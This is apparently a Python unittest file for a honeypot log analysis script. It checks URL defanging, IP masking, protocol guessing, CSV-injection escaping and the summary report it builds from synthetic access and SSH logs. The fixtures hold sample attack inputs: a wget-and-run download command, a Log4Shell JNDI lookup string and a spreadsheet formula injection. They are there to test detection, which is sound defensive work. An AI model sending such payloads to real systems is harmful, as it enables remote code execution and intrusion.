"""集計スクリプトの動作確認（GeoIP なし・標準ライブラリのみで動く範囲）"""

import json
import subprocess
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "analysis"))

import analyze  # noqa: E402

T0 = datetime(2026, 12, 7, tzinfo=timezone.utc)


def req(minutes, ip, path, **kw):
    r = {"type": "request", "ts": (T0 + timedelta(minutes=minutes)).isoformat(), "ip": ip,
         "src_port": 40000, "dst_port": 80, "method": "GET", "path": path, "version": "HTTP/1.1",
         "host": "198.51.100.1", "ua": "curl/8", "headers": [["Host", "198.51.100.1"]],
         "status": 200, "unko": 1, "bytes": 4}
    r.update(kw)
    return r


def ssh_entry(minutes, pid, msg):
    us = int((T0 + timedelta(minutes=minutes)).timestamp() * 1e6)
    return {"__REALTIME_TIMESTAMP": str(us), "_PID": str(pid), "MESSAGE": msg}


class HelpersTest(unittest.TestCase):
    def test_defang(self):
        self.assertEqual(analyze.defang("wget http://1.2.3.4/x.sh"), "wget hxxp://1[.]2[.]3[.]4/x.sh")
        self.assertEqual(analyze.defang("https://evil.example.com/a"), "hxxps://evil[.]example[.]com/a")

    def test_mask_ip(self):
        self.assertEqual(analyze.mask_ip("203.0.113.5"), "203.0.113.x")

    def test_guess_protocol(self):
        self.assertEqual(analyze.guess_protocol({"raw_hex": "160301"}), "TLS（HTTPS など）")
        self.assertEqual(analyze.guess_protocol({"raw_hex": b"SSH-2.0-Go".hex()}), "SSH")
        self.assertEqual(analyze.guess_protocol({"raw_hex": "0300002b"}), "RDP（Windows リモートデスクトップ）")
        self.assertEqual(analyze.guess_protocol({"raw_hex": "6c000b0000000000"}), "X11（Linux の画面表示）")

    def test_csv_safe(self):
        self.assertEqual(analyze.csv_safe("=HYPERLINK(\"x\")"), "'=HYPERLINK(\"x\")")
        self.assertEqual(analyze.csv_safe("/index.php"), "/index.php")

    def test_hide_self_ips(self):
        text = "Host 198.51.100.1 / hxxp://198.51.100[.]1/x / 198[.]51[.]100[.]1 / 198.51.100.x"
        self.assertNotIn("198", analyze.hide_self_ips(text, {"198.51.100.1"}))

    def test_classify(self):
        self.assertEqual(analyze.classify("/.env"), "環境変数・認証情報")
        self.assertEqual(analyze.classify("/wp-login.php"), "WordPress")


class AnalyzeEndToEndTest(unittest.TestCase):
    def test_summary(self):
        records = [
            {"type": "start", "ts": T0.isoformat(), "ports": [80, 8080]},
            req(0.1, "127.0.0.1", "/"),  # 自分の確認 → 除外される
            req(3, "203.0.113.5", "/.env"),
            req(4, "203.0.113.5", "/wp-login.php"),
            req(5, "198.51.100.7", "/cgi-bin/x", method="POST",
                body="cd /tmp; wget http://192.0.2.9/m.sh; sh m.sh; curl http://198.51.100.1/ok",
                body_bytes=40, body_truncated=False),
            req(6, "198.51.100.8", "/", ua="${jndi:ldap://192.0.2.9/a}",
                headers=[["Host", "x"], ["User-Agent", "${jndi:ldap://192.0.2.9/a}"]]),
            {"type": "raw", "ts": (T0 + timedelta(minutes=7)).isoformat(), "ip": "192.0.2.50",
             "src_port": 1, "dst_port": 8080, "raw_hex": "16030100", "raw_len": 4, "unko": 1, "bytes": 4},
            {"type": "empty", "ts": (T0 + timedelta(minutes=8)).isoformat(), "ip": "192.0.2.51",
             "src_port": 1, "dst_port": 80, "reason": "closed", "unko": 0, "bytes": 0},
            req(60 * 25, "203.0.113.99", "/late"),  # 観測期間外
        ]
        ssh = [
            ssh_entry(1, 100, "Accepted publickey for me from 192.0.2.200 port 1 ssh2"),
            ssh_entry(10, 200, "Invalid user admin from 192.0.2.60 port 5555"),
            ssh_entry(10, 200, "Connection closed by invalid user admin 192.0.2.60 port 5555 [preauth]"),
            ssh_entry(11, 201, "Connection closed by authenticating user root 192.0.2.61 port 1 [preauth]"),
            ssh_entry(12, 202, "Connection closed by 192.0.2.62 port 2 [preauth]"),
        ]
        with tempfile.TemporaryDirectory() as d:
            d = Path(d)
            (d / "access.jsonl").write_text("\n".join(json.dumps(r) for r in records))
            (d / "ssh.jsonl").write_text("\n".join(json.dumps(r) for r in ssh))
            subprocess.run(
                [sys.executable, str(ROOT / "analysis" / "analyze.py"), str(d / "access.jsonl"),
                 "--ssh", str(d / "ssh.jsonl"), "--out", str(d / "out")],
                check=True, capture_output=True,
            )
            md = (d / "out" / "summary.md").read_text()

        self.assertIn("| 最初のアクセスまでの時間 | 3分0秒 |", md)
        self.assertIn("| 総接続数 | 6 |", md)
        self.assertIn("| 　うち HTTP リクエスト | 4 |", md)
        self.assertIn("| 配送したうんこの数 | 5💩 |", md)
        self.assertIn("| SSH ログイン試行数 | 2 |", md)
        self.assertIn("hxxp://192[.]0[.]2[.]9/m.sh", md)
        self.assertIn("Log4Shell", md)
        self.assertIn("TLS（HTTPS など）", md)
        self.assertIn("203.0.113.x", md)
        self.assertNotIn("203.0.113.5", md)
        self.assertNotIn("http://192", md)
        self.assertNotIn("/late", md)
        self.assertNotIn("192.0.2.200", md)
        self.assertNotIn("198.51.100.1", md)  # ハニーポット自身の IP（Host ヘッダー）


if __name__ == "__main__":
    unittest.main()
